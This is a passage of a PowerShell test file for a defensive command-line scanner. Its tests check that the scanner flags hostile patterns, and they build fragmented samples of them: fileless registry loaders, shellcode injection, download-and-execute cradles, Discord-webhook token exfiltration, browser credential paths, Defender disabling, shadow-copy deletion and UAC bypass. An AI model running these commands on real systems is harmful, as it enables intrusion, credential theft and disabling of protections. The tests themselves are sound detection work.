        $h = New-WaechterFund -Modul System -Kategorie 'Prozess' -Schwere Hoch -Titel 'T' -Beschreibung 'B' -Ort 'C:\WaechterTest\werkzeug.exe' -Wert '"C:\WaechterTest\werkzeug.exe" --modus test2' -Daten @{ Quelle = 'Test' } -OhneWhitelist
        Assert-WaechterGleich $null $h.Whitelist '-OhneWhitelist'
    } finally {
        $script:WaechterWhitelist = $alt
        $script:WaechterWlCache = $null
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Befehl: harmlose Befehle bekommen 0 Punkte' -Skript {
    foreach ($t in @('', 'C:\Program Files\Foo\foo.exe --minimized', '"C:\Windows\system32\notepad.exe" C:\test.txt', 'explorer.exe', 'C:\Windows\system32\userinit.exe,',
                     'git commit -m "fix"', 'npm run build', 'python -m pip install requests', 'msbuild /p:Configuration=Release')) {
        $r = Test-WaechterBefehl -Text $t
        Assert-WaechterGleich 0 $r.Punkte ('Punkte fuer: ' + $t + ' -> ' + ($r.Indikatoren -join ','))
        Assert-WaechterFalsch $r.IstVerdaechtig ('verdaechtig: ' + $t)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Befehl: dateiloser Loader wird Kritisch' -Skript {
    $loader = Join-WaechterTestText @('explorer.exe,C:\Windows\System32\con', 'host.exe --head', 'less C:\Windows\System32\WindowsPowerShell\v1.0\power', 'shell.exe -w hid', 'den -nop -ep by', 'pass -c "&([Script', 'Block]::Cre', 'ate([System.Text.Encoding]::UTF8.GetString([Convert]::From', 'Base64String((Get-ItemProperty ''HKCU:\Envir', 'onment'').TestCache))))"')
    $r = Test-WaechterBefehl -Text $loader
    Assert-WaechterGleich 'Kritisch' $r.Schwere ('Schwere, Punkte ' + $r.Punkte)
    foreach ($n in @('conhost-headless', 'hidden', 'FromBase64String', 'scriptblock-create', 'kombi-registry-payload')) { Assert-WaechterEnthaelt $r.Indikatoren $n 'Indikatoren' }
    $shellcode = Join-WaechterTestText @('$k=(Get-ItemProperty ''HKLM:\SOFTWARE\Microsoft\Cryptography'').Machine', 'Guid; $b = $b -b', 'xor $k; [W]::Virtual', 'Alloc(0,1,0x3000,0x40); [W]::Create', 'Thread(0,0,$p,0,0,0)')
    $r2 = Test-WaechterBefehl -Text $shellcode
    Assert-WaechterEnthaelt $r2.Indikatoren 'kombi-shellcode' 'Shellcode-Kombi'
    Assert-WaechterEnthaelt $r2.Indikatoren 'kombi-xor-machineguid' 'XOR-MachineGuid-Kombi'
    Assert-WaechterWahr ($r2.Punkte -ge 80) ('Shellcode-Lader Kritisch, Punkte ' + $r2.Punkte)
}

Register-WaechterTest -Gruppe 'Common' -Name 'Befehl: Einzeltreffer niedrig, Kombinationen hoch' -Skript {
    $einzel = Test-WaechterBefehl -Text 'powershell.exe -NoProfile -File C:\Tools\build.ps1'
    Assert-WaechterWahr ($einzel.Punkte -lt 10) ('nur -NoProfile: ' + $einzel.Punkte)
    $wscript = Test-WaechterBefehl -Text 'wscript.exe C:\Windows\System32\gatherNetworkInfo.vbs'
    Assert-WaechterWahr ($wscript.Punkte -lt 25) ('wscript allein: ' + $wscript.Punkte)
    $dl = Join-WaechterTestText @('power', 'shell -w hid', 'den -c "I', 'EX (New-Object Net.Web', 'Client).Download', 'String(''http://example.invalid/a.ps1'')"')
    $r = Test-WaechterBefehl -Text $dl
    Assert-WaechterEnthaelt $r.Indikatoren 'kombi-download-ausfuehren' 'Download+Ausfuehren'
    Assert-WaechterWahr ($r.Punkte -ge 80) ('Download-Cradle Kritisch, Punkte ' + $r.Punkte)
    $hook = Test-WaechterBefehl -Text (Join-WaechterTestText @('https://discord.com/api/web', 'hooks/123/abc ', '\Local Storage\level', 'db'))
    Assert-WaechterEnthaelt $hook.Indikatoren 'kombi-exfiltration' 'Exfiltration'
    $miner = Test-WaechterBefehl -Text (Join-WaechterTestText @('x.exe -o stratum', '+tcp://pool.example.invalid:3333 --donate', '-level 1'))
    Assert-WaechterEnthaelt $miner.Indikatoren 'miner' 'Miner'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Befehl: ConPTY-conhost harmlos, IP-URLs, Base64-Ausnahmen' -Skript {
    $conpty = Test-WaechterBefehl -Text '\\?\C:\Windows\system32\conhost.exe --headless --width 80 --height 24 --signal 0x4f4 --server 0x500'
    Assert-WaechterGleich 0 $conpty.Punkte 'ConPTY-Aufruf ist kein Indikator'
    Assert-WaechterGleich 0 (Test-WaechterBefehl -Text 'curl http://127.0.0.1:8080/api http://192.168.1.10/x').Punkte 'private IPs'
    Assert-WaechterEnthaelt (Test-WaechterBefehl -Text 'curl http://203.0.113.7/a').Indikatoren 'ip-url' 'oeffentliche IP'
    $bytes = New-Object byte[] 600
    for ($i = 0; $i -lt $bytes.Length; $i++) { $bytes[$i] = [byte](($i * 7 + 3) % 256) }
    $b64 = [Convert]::ToBase64String($bytes)
    Assert-WaechterEnthaelt (Test-WaechterBefehl -Text ('x = "' + $b64 + '"')).Indikatoren 'base64-blob' 'langer Base64-Block'
    Assert-WaechterGleich 0 (Test-WaechterBefehl -Text ('<img src="data:image/png;base64,' + $b64 + '">')).Punkte 'Bild-Data-URI'
    $pe = New-Object byte[] 120
    $pe[0] = 0x4D; $pe[1] = 0x5A; $pe[2] = 0x90; $pe[4] = 0x03; $pe[8] = 0x04; $pe[12] = 0xFF; $pe[13] = 0xFF
    $peB64 = [Convert]::ToBase64String($pe)
    Assert-WaechterEnthaelt (Test-WaechterBefehl -Text ('data = "' + $peB64 + '"')).Indikatoren 'pe-base64' 'Base64-PE (TVqQ)'
    $zw = Test-WaechterBefehl -Text ('if (a) {' + [string][char]0x202E + ' } ')
    Assert-WaechterEnthaelt $zw.Indikatoren 'unsichtbare-zeichen' 'Bidi-Zeichen'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Stichwoerter nur ueber Platzhalter, Tabelle und Kombis vollstaendig eingesetzt' -Skript {
    $wb = $script:WaechterStichwort
    Assert-WaechterWahr ($wb.Count -ge 60) ('Woerterbuch: ' + $wb.Count + ' Eintraege')
    foreach ($s in @($wb.Keys)) {
        Assert-WaechterWahr ([string]$s -cmatch '^[A-Za-z][A-Za-z0-9]*$') ('Schluessel nur ASCII: ' + $s)
        Assert-WaechterWahr (-not [string]::IsNullOrEmpty([string]$wb[$s])) ('Wort gesetzt: ' + $s)
        foreach ($s2 in @($wb.Keys)) { Assert-WaechterWahr (([string]$s).IndexOf([string]$wb[$s2], [System.StringComparison]::OrdinalIgnoreCase) -lt 0) ('Schluessel ' + $s + ' enthaelt das Stichwort von ' + $s2) }
    }
    $wort = [string]$wb['PS']
    Assert-WaechterGleichExakt ('a' + $wort + 'b') (ConvertFrom-WaechterPlatzhalter 'a{{PS}}b') 'Platzhalter eingesetzt'
    Assert-WaechterGleichExakt $wort.ToLowerInvariant() (ConvertFrom-WaechterPlatzhalter '{{PS|k}}') '|k: Kleinbuchstaben'
    Assert-WaechterGleichExakt $wort.ToUpperInvariant() (ConvertFrom-WaechterPlatzhalter '{{PS|g}}') '|g: Grossbuchstaben'
    Assert-WaechterGleichExakt 'Write-Output test' (ConvertFrom-WaechterPlatzhalter 'Write-Output test') 'Text ohne Platzhalter bleibt'
    Assert-WaechterGleichExakt 'x {{ y }} {{1}} {{-a}}' (ConvertFrom-WaechterPlatzhalter 'x {{ y }} {{1}} {{-a}}') '{{ vor anderen Zeichen als Buchstaben bleibt'
    Assert-WaechterWahr ([string]::IsNullOrEmpty((ConvertFrom-WaechterPlatzhalter $null))) '$null'
    Assert-WaechterFehler { ConvertFrom-WaechterPlatzhalter 'a {{GibtEsNicht}} b' } 'unbekannter Schluessel bricht ab'
    Assert-WaechterFehler { ConvertFrom-WaechterPlatzhalter 'a {{PS} b' } 'unvollstaendiger Platzhalter bricht ab'
    Assert-WaechterFehler { ConvertFrom-WaechterPlatzhalter 'a {{PS|x}} b' } 'unbekannte Schreibweise bricht ab'
    $offen = New-WaechterRegex -Muster '\{\{[A-Za-z]' -MitGrossKlein
    $namen = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::Ordinal)
    foreach ($ind in $script:WaechterIndikatoren) {
        foreach ($x in (@([string]$ind.Name, $ind.Regex.ToString(), [string]$ind.Beschreibung) + @($ind.Vorfilter))) {
            if ($null -ne $x) { Assert-WaechterFalsch ($offen.IsMatch([string]$x)) ('offener Platzhalter bei ' + $ind.Name) }
        }
        Assert-WaechterWahr ($ind.Gewicht -gt 0) ('Gewicht > 0: ' + $ind.Name)
        if ($null -ne $ind.NurMit) { foreach ($n in $ind.NurMit) { Assert-WaechterWahr ($namen.Contains([string]$n)) ('NurMit von ' + $ind.Name + ' nennt keinen Indikator weiter oben: ' + $n) } }
        Assert-WaechterWahr ($namen.Add([string]$ind.Name)) ('Name doppelt: ' + $ind.Name)
    }
    Assert-WaechterWahr ($namen.Count -ge 69) ('Indikatoren: ' + $namen.Count)
    $kombiNamen = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::Ordinal)
    foreach ($k in $script:WaechterKombis) {
        foreach ($x in @([string]$k.Name, [string]$k.Beschreibung)) { Assert-WaechterFalsch ($offen.IsMatch($x)) ('offener Platzhalter bei ' + $k.Name) }
        Assert-WaechterWahr ($k.Bonus -gt 0) ('Bonus > 0: ' + $k.Name)
        Assert-WaechterWahr ($kombiNamen.Add([string]$k.Name) -and -not $namen.Contains([string]$k.Name)) ('Kombi-Name eindeutig: ' + $k.Name)
        foreach ($g in $k.Alle) { foreach ($n in $g) { Assert-WaechterWahr ($namen.Contains([string]$n)) ('Kombi ' + $k.Name + ' nennt keinen Indikator: ' + $n) } }
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Jedes Muster trifft nach dem Laden seine Probe (Erkennung unveraendert)' -Skript {
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output test'))
    $blob = New-Object byte[] 600
    for ($i = 0; $i -lt $blob.Length; $i++) { $blob[$i] = [byte](($i * 7 + 3) % 256) }
    $pe = New-Object byte[] 120
    $pe[0] = 0x4D; $pe[1] = 0x5A; $pe[2] = 0x90; $pe[4] = 0x03; $pe[8] = 0x04; $pe[12] = 0xFF; $pe[13] = 0xFF
    $codes = 'String.{{ZeichenCode}}(87,114,105,116,101,45,79,117,116,112,117,116)'
    $proben = [ordered]@{
        '{{KodiertBefehl|k}}'           = ('{{PS|k}} -e ' + $b64)
        '{{B64Text}}'                   = '[Convert]::{{B64Text}}($s)'
        'base64-dekodieren'             = 'x = {{B64Js}}(s)'
        '{{FensterVersteckt|k}}'        = ('{{PS|k}} ' + (Join-WaechterTestText @('-w', ' h')) + ' -File C:\Tools\a.ps1')
        'vbs-versteckt'                 = 'sh.Run "notepad.exe", 0'
        '{{RichtlinieUmg|k}}'           = '{{PS|k}} -ep {{RichtlinieUmg|k}} -File C:\Tools\a.ps1'
        '{{OhneProf|k}}'                = '{{PS|k}} -{{OhneProf}}'
        '{{TextAusfKurz}}'              = '{{TextAusfLang}} $a'
        '{{Skriptblock|k}}-create'      = '[{{Skriptblock}}]::Create($a)'
        'download'                      = '$w.{{DlText}}($u)'
        '{{WebKl|k}}'                   = 'New-Object Net.{{WebKl}}'
        'webrequest'                    = '{{WebAnf}} -Uri https://example.invalid/'
        'bits'                          = '{{BitsPs}} -Source https://example.invalid/a -Destination C:\WaechterTest\a'
        '{{ZertWerkz}}'                 = '{{ZertWerkz}} -{{Dekod}} C:\WaechterTest\a.txt C:\WaechterTest\b.bin'
        '{{HtmlHost}}'                  = '{{HtmlHost}}.exe C:\Tools\hilfe.hta'
        '{{DllReg}}-remote'             = '{{DllReg}} /s /i:https://example.invalid/a'
        '{{DllStart}}-skript'           = '{{DllStart}}.exe {{SchemaJ}}:void(0)'
        'skripthost'                    = '{{SkriptW}} C:\Tools\a.vbs'
        '{{KonsHost}}-{{KonsKopflos}}'  = '{{KonsHost}}.exe --{{KonsKopflos}} notepad.exe'
        'speicher-injektion'            = '[W]::{{SpeicherRes}}(0, 1, 0x3000, 0x40)'
        'thread-start'                  = '[W]::{{ThreadNeu}}(0, 0, $p, 0, 0, 0)'
        '{{SpeicherSchreib|k}}'         = '[W]::{{SpeicherSchreib}}($h, $a, $b, 1, [ref]0)'
        'funktionszeiger'               = (Join-WaechterTestText @('[Runtime.InteropServices.Marshal]::GetDelegateFor', 'FunctionPointer($p, $t)'))
        'xor'                           = '$b = $b -{{Xor}} 1'
        '{{Masch|k}}'                   = '(Get-ItemProperty x).{{Masch}}'
        'defender-ausnahme'             = ('{{DefHinzu}} ' + (Join-WaechterTestText @('-Exclusion', 'Path C:\WaechterTest')))
        'defender-abschalten'           = ('{{DefSetzen}} ' + (Join-WaechterTestText @('-Disable', 'RealtimeMonitoring $true')))
        'aufgabe-anlegen'               = '{{AufgCmd}} /create /tn WaechterTest /tr notepad.exe /sc once /st 00:00'
        'autostart-run'                 = (Join-WaechterTestText @('reg add HKCU\Software\Microsoft\Windows\CurrentVersion\R', 'un /v WaechterTest /d notepad.exe'))
        'logon-skript'                  = 'reg add HKCU\Environment /v {{AnmSkript}} /d C:\Tools\a.cmd'
        '{{AnmHost|k}}-shell'           = 'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\{{AnmHost}}" /v Shell /d explorer.exe'
        'discord-webhook'               = (Join-WaechterTestText @('https://discord.com/api/web', 'hooks/123/abc'))
        'telegram-bot'                  = (Join-WaechterTestText @('https://api.tele', 'gram.org/bot123:abc/getMe'))
        'paste-dienst'                  = (Join-WaechterTestText @('https://paste', 'bin.com/raw/abc'))
        'github-raw'                    = 'https://raw.githubusercontent.com/example/projekt/main/a.txt'
        'ip-url'                        = 'https://203.0.113.7/a'
        'pipe-shell'                    = '{{LaderC}} -s https://example.invalid/x.sh | sh'
        'pipe-{{TextAusfKurz}}'         = 'Write-Output test | {{TextAusfKurz}}'
        'base64-blob'                   = ('x = "' + [Convert]::ToBase64String($blob) + '"')
        'pe-base64'                     = ('data = "' + [Convert]::ToBase64String($pe) + '"')
        'pe-hex'                        = 'data = "4d5a900003000000040000000000ffff"'
        'registry-lesen'                = 'Get-ItemProperty HKCU:\Software\WaechterTest'
        'environment-lesen'             = 'Get-ItemProperty HKCU:\Environment'
        'assembly-laden'                = (Join-WaechterTestText @('[Reflection.Assem', 'bly]::Lo', 'ad($b)'))
        '{{ScanSchnitt}}-umgehung'      = '{{ScanSchnitt}}InitFailed'
        'char-obfuskation'              = '[char]87+[char]114+[char]105+[char]116+[char]101+[char]45+[char]79'
        'schattenkopie-loeschen'        = (Join-WaechterTestText @('vssadmin del', 'ete shadows /all /quiet'))
        'protokoll-loeschen'            = (Join-WaechterTestText @('wevtutil', ' cl WaechterTest'))
        'firewall-aus'                  = (Join-WaechterTestText @('netsh advfirewall set all', 'profiles state off'))
        'prozess-wmi'                   = '{{WmiKurz}} process call create notepad.exe'
        'miner'                         = (Join-WaechterTestText @('x.exe -o stratum', '+tcp://pool.example.invalid:3333'))
        'tor'                           = 'http://example.onion/'
        'browserdaten'                  = (Join-WaechterTestText @('C:\Users\x\AppData\Local\Browser\User Data\Default\Login', ' Data'))
        'discord-token'                 = (Join-WaechterTestText @('C:\Users\x\AppData\Roaming\discord\Local Stor', 'age\leveldb'))
        'uac-umgehung'                  = (Join-WaechterTestText @('fod', 'helper.exe'))
        'unsichtbare-zeichen'           = ('if (a) {' + [string][char]0x202E + ' }')
        'defender-richtlinie'           = (Join-WaechterTestText @('reg add "HKLM\SOFTWARE\Poli', 'cies\Microsoft\Windows Def', 'ender\WaechterTest" /v Test /d test /f'))
        '{{HtmlHost}}-skript'           = '{{HtmlHost}}.exe https://example.invalid/a.hta'
        '{{Msi}}-remote'                = '{{Msi}} /q /i https://example.invalid/setup.msi'
        'dll-tarnung'                   = '{{DllStart}}.exe %APPDATA%\WaechterTest\bild.png,Start'
        '{{ForF}}-ausfuehren'           = '{{ForF}} /p C:\WaechterTest /m *.txt /c "cmd /c echo test"'
        'start-minimiert'               = 'start /min {{PS|k}} -File C:\Tools\a.ps1'
        'aufgabe-verdaechtig'           = '{{AufgCmd}} /create /tn WaechterTest /sc minute /mo 5 /tr notepad.exe'
        'download-starten'              = '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & C:\Users\Public\a.exe'
        'zeichencode-kette'             = $codes
        'hex-zeichenkette'              = '"\x57\x72\x69\x74\x65\x2d\x4f\x75\x74\x70\x75\x74"'
        '{{JsAusf}}-aufruf'             = ('var s = ' + $codes + '; {{JsAusf}}(s);')
        'aufruf-zusammengesetzt'        = '& (gcm Write-Outp*) test'
        'cmd-caret'                     = 'n^ot^ep^ad C:\WaechterTest\a.txt'
        'cmd-teilstring'                = 'echo %x:~1,1%%x:~2,1%%x:~3,1%'
        '{{PS|k}}'                      = '{{PS|k}}.exe -File C:\Tools\a.ps1'
    }
    $geprueft = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::Ordinal)
    foreach ($schluessel in @($proben.Keys)) {
        $name = ConvertFrom-WaechterPlatzhalter ([string]$schluessel)
        Assert-WaechterWahr ($geprueft.Add($name)) ('Probe doppelt: ' + $name)
        $r = Test-WaechterBefehl -Text (ConvertFrom-WaechterPlatzhalter ([string]$proben[$schluessel]))
        Assert-WaechterEnthaelt $r.Indikatoren $name ('Probe fuer ' + $name)
        $t = $null
        foreach ($x in $r.Treffer) { if ([string]::Equals([string]$x.Name, $name, [System.StringComparison]::Ordinal)) { $t = $x } }
        Assert-WaechterWahr (-not [string]::IsNullOrEmpty([string]$t.Ausschnitt)) ('Ausschnitt fuer ' + $name)
    }
    foreach ($ind in $script:WaechterIndikatoren) { Assert-WaechterWahr ($geprueft.Contains([string]$ind.Name)) ('keine Probe fuer ' + $ind.Name) }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Erkennungsrunde: neue Indikatoren je mit Treffer und Gegenbeispiel, Gewichte und Kombis' -Skript {
    $codes = 'String.{{ZeichenCode}}(87,114,105,116,101,45,79,117,116,112,117,116)'
    $faelle = @(
        @('defender-richtlinie', $true, (Join-WaechterTestText @('reg add "HKLM\SOFTWARE\Poli', 'cies\Microsoft\Windows Def', 'ender\WaechterTest" /v Test /d test /f'))),
        @('defender-richtlinie', $false, (Join-WaechterTestText @('reg query "HKLM\SOFTWARE\Poli', 'cies\Microsoft\Windows Def', 'ender"'))),
        @('{{HtmlHost}}-skript', $true, '{{HtmlHost}}.exe \\server.example.invalid\freigabe\a.hta'),
        @('{{HtmlHost}}-skript', $false, '{{HtmlHost}}.exe C:\Tools\hilfe.hta'),
        @('{{Msi}}-remote', $true, '{{Msi}} /q /i https://example.invalid/setup.msi'),
        @('{{Msi}}-remote', $false, '{{Msi}} /i C:\WaechterTest\setup.msi /qn'),
        @('dll-tarnung', $true, '{{DllStart}}.exe %APPDATA%\WaechterTest\bild.png,Start'),
        @('dll-tarnung', $true, '{{DllReg}} /s C:\Users\Public\WaechterTest\daten.dat'),
        @('dll-tarnung', $false, '{{DllStart}}.exe %APPDATA%\WaechterTest\hilfe.dll,Start'),
        @('dll-tarnung', $false, ('{{DllStart}}.exe ' + [Environment]::SystemDirectory + '\WaechterTest.png,Start')),
        @('{{ForF}}-ausfuehren', $true, '{{ForF}} /p C:\WaechterTest /m *.txt /c "cmd /c echo test"'),
        @('{{ForF}}-ausfuehren', $true, '{{ForF}} /p "C:\Waechter Test" /m *.txt /c "cmd /c echo test"'),
        @('{{ForF}}-ausfuehren', $false, '{{ForF}} /p C:\WaechterTest /m *.log /d -30 /c "cmd /c del @path"'),
        @('{{ForF}}-ausfuehren', $false, '{{ForF}} /p "C:\Waechter Test" /s /m *.tmp /c "cmd /c del /q @file"'),
        @('start-minimiert', $true, 'start /min {{PS|k}} -File C:\Tools\a.ps1'),
        @('start-minimiert', $true, 'start "" /min cmd /c echo test'),
        @('start-minimiert', $true, 'start /b /min "" "C:\Program Files\PowerShell\7\{{PSKern}}.exe" -File C:\Tools\a.ps1'),
        @('start-minimiert', $false, 'start /min notepad.exe C:\test.txt'),
        @('start-minimiert', $false, 'start /min build.cmd'),
        @('start-minimiert', $false, 'start /min "" "C:\Tools\server.exe" --script C:\Tools\cmd\run.cmd'),
        @('aufgabe-verdaechtig', $true, '{{AufgCmd}} /create /tn WaechterTest /sc minute /mo 5 /tr notepad.exe'),
        @('aufgabe-verdaechtig', $true, '{{AufgCmd}} /create /tn WaechterTest /sc daily /tr "%APPDATA%\WaechterTest\a.exe"'),
        @('aufgabe-verdaechtig', $true, '{{AufgNeu}}Action -Execute C:\Users\Public\WaechterTest\a.exe'),
        @('aufgabe-verdaechtig', $false, '{{AufgCmd}} /create /tn WaechterTest /sc daily /tr notepad.exe'),
        @('aufgabe-verdaechtig', $false, '{{AufgCmd}} /query /tn WaechterTest /sc minute'),
        @('aufgabe-verdaechtig', $false, '{{AufgNeu}}Action -Execute notepad.exe'),
        @('download-starten', $true, '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & C:\Users\Public\a.exe'),
        @('download-starten', $true, '{{LaderW}} https://example.invalid/a.sh && sh a.sh'),
        @('download-starten', $true, '{{WebAnfKurz}} https://example.invalid/a.exe -OutFile $z; & $z'),
        @('download-starten', $false, '{{LaderC}} -o C:\Users\Public\a.zip https://example.invalid/a.zip'),
        @('download-starten', $false, '{{LaderC}} -o C:\Users\Public\a.zip https://example.invalid/a.zip; Expand-Archive C:\Users\Public\a.zip C:\Users\Public\x'),
        @('download-starten', $false, '{{LaderC}} -o a.exe https://example.invalid/a.exe; Get-FileHash a.exe'),
        @('download-starten', $false, '$z = "C:\Users\Public\a.txt"; {{WebAnfKurz}} https://example.invalid/a.txt -OutFile $z; $z'),
        @('zeichencode-kette', $true, $codes),
        @('zeichencode-kette', $false, 'String.{{ZeichenCode}}(72,105)'),
        @('zeichencode-kette', $false, 'String.{{ZeichenCode}}(0,1,2,3,4,5,6,7,8,200,255)'),
        @('hex-zeichenkette', $true, '"\x57\x72\x69\x74\x65\x2d\x4f\x75\x74\x70\x75\x74"'),
        @('hex-zeichenkette', $false, '"\x00\x01\x02\x03\x04\x05\x06\x07\x08\x0b\x0c"'),
        @('hex-zeichenkette', $false, '"\x41\x42"'),
        @('{{JsAusf}}-aufruf', $true, ('var s = ' + $codes + '; {{JsAusf}}(s);')),
        @('{{JsAusf}}-aufruf', $false, 'var y = {{JsAusf}}(x);'),
        @('aufruf-zusammengesetzt', $true, '& (gcm Write-Outp*) test'),
        @('aufruf-zusammengesetzt', $true, '& ("Write-" + "Output") test'),
        @('aufruf-zusammengesetzt', $false, '& (Join-Path $a $b) test'),
        @('aufruf-zusammengesetzt', $false, '$x = "Write-" + "Output"'),
        @('{{FensterVersteckt|k}}', $true, ('{{PS|k}} ' + (Join-WaechterTestText @('-w', ' h')) + ' -File C:\Tools\a.ps1')),
        @('{{FensterVersteckt|k}}', $true, ('{{PS|k}} ' + (Join-WaechterTestText @('-wi', 'n hid')) + ' -File C:\Tools\a.ps1')),
        @('{{FensterVersteckt|k}}', $false, 'robocopy C:\a D:\b /w:1'),
        @('{{FensterVersteckt|k}}', $false, '{{PS|k}} -{{FensterStil}} Normal -File C:\Tools\a.ps1'),
        @('pipe-shell', $true, '{{LaderC}} -s https://example.invalid/a.ps1 | {{PS|k}}'),
        @('pipe-shell', $true, '{{LaderC}} -s https://example.invalid/a.ps1 | {{PSKern}} -'),
        @('pipe-shell', $true, '{{LaderC}} -s https://example.invalid/a.cmd | cmd'),
        @('pipe-shell', $false, '{{LaderC}} -s https://example.invalid/daten.json | jq .'),
        @('pipe-shell', $false, '{{LaderC}} -s https://example.invalid/a.txt | {{PS|k}} -File C:\Tools\a.ps1'),
        @('pipe-shell', $false, '{{LaderC}} -s https://example.invalid/a.txt | cmd /c sort'),
        @('kombi-wmi-skript', $true, ('{{WmiKurz}} process call create "{{PS|k}} ' + (Join-WaechterTestText @('-w', ' h')) + ' -File C:\Tools\a.ps1"')),
        @('kombi-wmi-skript', $false, '{{WmiKurz}} process call create notepad.exe'),
        @('kombi-kette-ausfuehren', $true, ('var s = ' + $codes + '; {{JsAusf}}(s);')),
        @('kombi-kette-ausfuehren', $false, $codes),
        @('kombi-download-ausfuehren', $true, '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & C:\Users\Public\a.exe')
    )
    $nr = 0
    foreach ($f in $faelle) {
        $nr++
        $name = ConvertFrom-WaechterPlatzhalter ([string]$f[0])
        $r = Test-WaechterBefehl -Text (ConvertFrom-WaechterPlatzhalter ([string]$f[2]))
        $hat = $false
        foreach ($x in $r.Indikatoren) { if ([string]::Equals([string]$x, $name, [System.StringComparison]::Ordinal)) { $hat = $true } }
        Assert-WaechterGleich ([bool]$f[1]) $hat ('Fall ' + $nr + ': ' + $name)
    }
    $gewicht = @{}
    foreach ($ind in $script:WaechterIndikatoren) { $gewicht[[string]$ind.Name] = $ind.Gewicht }
    foreach ($n in @('defender-ausnahme', 'defender-abschalten', 'defender-richtlinie', '{{DllReg}}-remote', '{{DllStart}}-skript')) {
        Assert-WaechterGleich 50 $gewicht[(ConvertFrom-WaechterPlatzhalter $n)] ('Gewicht ' + $n)
    }
    Assert-WaechterGleich 25 $gewicht['bits'] 'Gewicht bits'
    foreach ($t in @(('{{DefSetzen}} ' + (Join-WaechterTestText @('-Disable', 'RealtimeMonitoring $true'))),
                     '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & C:\Users\Public\a.exe',
                     '{{LaderC}} -s https://example.invalid/a.ps1 | {{PS|k}}')) {
        $r = Test-WaechterBefehl -Text (ConvertFrom-WaechterPlatzhalter $t)
        Assert-WaechterWahr ($r.Punkte -ge 50) ('mindestens Hoch: ' + ($r.Indikatoren -join ',') + ' = ' + $r.Punkte)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Zeitlimit je Suche: 2 s fuer New-WaechterRegex, alle Indikatoren und Regex-Variablen; abgelaufen wird es erkannt und weitergeworfen, nie still als sauber' -Skript {
    $zwei = [TimeSpan]::FromSeconds(2)
    Assert-WaechterGleich $zwei $script:WaechterRegexZeitlimit 'Standard 2 s'
    Assert-WaechterGleich $zwei (New-WaechterRegex -Muster 'a').MatchTimeout 'New-WaechterRegex ohne -Zeitlimit'
    Assert-WaechterGleich ([TimeSpan]::FromMilliseconds(250)) (New-WaechterRegex -Muster 'a' -Zeitlimit ([TimeSpan]::FromMilliseconds(250))).MatchTimeout '-Zeitlimit'
    Assert-WaechterFehler { New-WaechterRegex -Muster 'a' -Zeitlimit ([TimeSpan]::Zero) } 'Zeitlimit 0 ist ungueltig'
    foreach ($ind in $script:WaechterIndikatoren) { Assert-WaechterGleich $zwei $ind.Regex.MatchTimeout ('Indikator ' + $ind.Name) }
    $quelle = [System.IO.File]::ReadAllText((Join-Path $script:WaechterWurzel 'lib\Common.ps1'))
    $namen = @(foreach ($m in [regex]::Matches($quelle, '(?m)^\s*\$script:(Waechter\w+)\s*=\s*New-WaechterRegex\b')) { $m.Groups[1].Value })
    Assert-WaechterWahr ($namen.Count -ge 25) ('Regex-Variablen in Common: ' + $namen.Count)
    foreach ($n in $namen) {
        $v = Get-Variable -Scope Script -Name $n -ValueOnly
        Assert-WaechterWahr ($v -is [System.Text.RegularExpressions.Regex]) ('Regex: ' + $n)
        Assert-WaechterGleich $zwei $v.MatchTimeout ('$script:' + $n)
    }
    $langsam = New-WaechterRegex -Muster '(\w+\s?)+$' -Zeitlimit ([TimeSpan]::FromMilliseconds(30))
    $as = [string]::new([char]'a', 40) + '!'
    $fehler = $null
    try { [void]$langsam.IsMatch($as) } catch { $fehler = $_ }
    Assert-WaechterWahr ($null -ne $fehler) 'Zeitlimit laeuft ab'
    Assert-WaechterWahr (Test-WaechterZeitlimitFehler $fehler) 'ErrorRecord erkannt'
    Assert-WaechterWahr (Test-WaechterZeitlimitFehler $fehler.Exception) 'Exception erkannt'
    $innen = New-Object System.Text.RegularExpressions.RegexMatchTimeoutException('a', '(\w+\s?)+$', ([TimeSpan]::FromMilliseconds(30)))
    $aussen = New-Object System.InvalidOperationException('aussen', (New-Object System.Exception('mitte', $innen)))
    Assert-WaechterWahr (Test-WaechterZeitlimitFehler $aussen) 'verschachtelt erkannt'
    Assert-WaechterFalsch (Test-WaechterZeitlimitFehler $null) '$null'
    Assert-WaechterFalsch (Test-WaechterZeitlimitFehler (New-Object System.InvalidOperationException('x'))) 'anderer Fehler'
    $anderer = $null
    try { [void][System.IO.File]::ReadAllBytes('') } catch { $anderer = $_ }
    Assert-WaechterFalsch (Test-WaechterZeitlimitFehler $anderer) 'anderer ErrorRecord'
    $ps = $null
    foreach ($ind in $script:WaechterIndikatoren) { if ([string]::Equals([string]$ind.Name, (ConvertFrom-WaechterPlatzhalter '{{PS|k}}'), [System.StringComparison]::Ordinal)) { $ps = $ind } }
    $altRx = $ps.Regex
    try {
        $ps.Regex = $langsam
        $f0 = $null
        try { [void](Test-WaechterBefehl -Text ((ConvertFrom-WaechterPlatzhalter '{{PS|k}} ') + $as)) } catch { $f0 = $_ }
        Assert-WaechterWahr (Test-WaechterZeitlimitFehler $f0) 'Test-WaechterBefehl wirft das Zeitlimit weiter'
    } finally { $ps.Regex = $altRx }
    $alt = $script:WaechterAblageNameRegex
    try {
        $script:WaechterAblageNameRegex = $langsam
        $f1 = $null
        try { [void](Test-WaechterBefehlOrt -Pfad ('C:\WaechterTest\' + $as + '\x.txt') -Ablage) } catch { $f1 = $_ }
        Assert-WaechterWahr (Test-WaechterZeitlimitFehler $f1) 'Test-WaechterBefehlOrt wirft weiter'
    } finally { $script:WaechterAblageNameRegex = $alt }
    $alt = $script:WaechterLaufwerkPfadRegex
    try {
        $script:WaechterLaufwerkPfadRegex = $langsam
        $f2 = $null
